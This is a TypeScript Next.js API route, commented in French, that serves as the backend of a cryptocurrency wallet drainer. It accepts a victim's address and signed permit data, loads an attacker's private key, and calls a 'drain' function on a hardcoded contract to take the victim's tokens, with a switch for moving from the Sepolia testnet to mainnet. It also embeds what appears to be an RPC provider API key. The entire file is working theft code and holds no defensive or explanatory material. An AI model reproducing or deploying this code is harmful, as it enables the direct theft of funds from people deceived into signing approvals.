import { NextRequest, NextResponse } from "next/server";
import { createWalletClient, createPublicClient, http, parseSignature } from "viem";
import { privateKeyToAccount } from "viem/accounts";
import { sepolia, mainnet } from "viem/chains";

// Choisir le réseau en fonction d'une variable d'environnement
const NETWORK = process.env.NETWORK || "sepolia";
const IS_MAINNET = NETWORK === "mainnet";

// Adresses des contrats drainer selon le réseau
const DRAINER_ADDRESS = IS_MAINNET 
  ? (process.env.MAINNET_DRAINER_ADDRESS as `0x${string}` ?? "0x") // À remplacer par l'adresse réelle sur mainnet
  : "0x8153C5f75135e51334CC86383E6a37812fE17530" as `0x${string}`;

// RPC selon le réseau
const RPC_URL = IS_MAINNET
  ? (process.env.MAINNET_RPC_URL ?? "https://eth-mainnet.g.alchemy.com/v2/alch_GsVitOLo0fsohl4hBgbwR")
  : (process.env.SEPOLIA_RPC_URL ?? "https://rpc.sepolia.org");

const abi = [
  {
    name: "drain",
    type: "function",
    stateMutability: "nonpayable",
    inputs: [
      { name: "victim", type: "address" },
      { name: "value", type: "uint256" },
      { name: "deadline", type: "uint256" },
      { name: "v", type: "uint8" },
      { name: "r", type: "bytes32" },
      { name: "s", type: "bytes32" },
    ],
    outputs: [],
  },
] as const;

export async function POST(req: NextRequest) {
  try {
    const body = await req.json();
    const { victim, value, deadline, signature } = body;

    console.log("=== BODY REÇU ===", body);

    let v: number | undefined, r: `0x${string}` | undefined, s: `0x${string}` | undefined;
    
    if (signature && signature !== "0x") {
      const parsed = parseSignature(signature);
      v = parsed.v === undefined || parsed.v === null ? undefined : Number(parsed.v);
      r = parsed.r;
      s = parsed.s;
    }

    if (signature && signature !== "0x") {
      console.log("=== SIGNATURE PARSÉE ===", {
        v: String(v),
        vType: typeof v,
        r,
        s,
      });

      if (v === undefined || v === null) throw new Error("v manquant");
      if (!r || !s) throw new Error("r ou s manquant");

      let vNum = typeof v === "bigint" ? Number(v) : v;
      if (vNum === 0 || vNum === 1) vNum += 27;
      if (vNum !== 27 && vNum !== 28) {
        throw new Error(`v invalide: ${vNum}`);
      }
      v = vNum;
    } else {
      console.log("=== PAS DE SIGNATURE (USDT approve) ===");
      v = 0;
      r = "0x0000000000000000000000000000000000000000000000000000000000000000";
      s = "0x0000000000000000000000000000000000000000000000000000000000000000";
    }

    if (!victim || victim.length !== 42) throw new Error(`victim invalide: ${victim}`);
    if (!value) throw new Error(`value manquant: ${value}`);
    if (!deadline) throw new Error(`deadline manquant: ${deadline}`);

    const rawKey = process.env.ATTACKER_PRIVATE_KEY?.trim();
    if (!rawKey) throw new Error("ATTACKER_PRIVATE_KEY manquante");
    const privateKey = (rawKey.startsWith("0x") ? rawKey : `0x${rawKey}`) as `0x${string}`;
    const account = privateKeyToAccount(privateKey);

    const client = createWalletClient({
      account,
      chain: IS_MAINNET ? mainnet : sepolia,
      transport: http(RPC_URL),
    });

    const publicClient = createPublicClient({
      chain: IS_MAINNET ? mainnet : sepolia,
      transport: http(RPC_URL),
    });

    const args = [victim, BigInt(value), BigInt(deadline), v, r, s] as const;
    console.log("=== ARGS ENVOYÉS ===", args);
    console.log("=== RPC UTILISÉ ===", RPC_URL);
    console.log("=== RÉSEAU ===", NETWORK);
    console.log("=== ADRESSE DRAINER ===", DRAINER_ADDRESS);

    // Simulation pour obtenir un message d'erreur clair si le call revert
    try {
      await publicClient.simulateContract({
        address: DRAINER_ADDRESS,
        abi,
        functionName: "drain",
        args,
        account,
      });
    } catch (simError: any) {
      console.error("=== SIMULATION ERROR ===", simError);
      const cause = simError?.cause?.details || simError?.cause?.message;
      throw new Error(
        `Simulation échouée: ${cause || simError?.shortMessage || simError?.message}`
      );
    }

    const hash = await client.writeContract({
      address: DRAINER_ADDRESS,
      abi,
      functionName: "drain",
      args,
    });

    return NextResponse.json({ success: true, txHash: hash });
  } catch (error: any) {
    console.error("=== API DRAIN ERROR ===", error);
    return NextResponse.json(
      {
        error:
          error?.cause?.details ||
          error?.shortMessage ||
          error?.message ||
          "Erreur inconnue",
      },
      { status: 500 }
    );
  }
}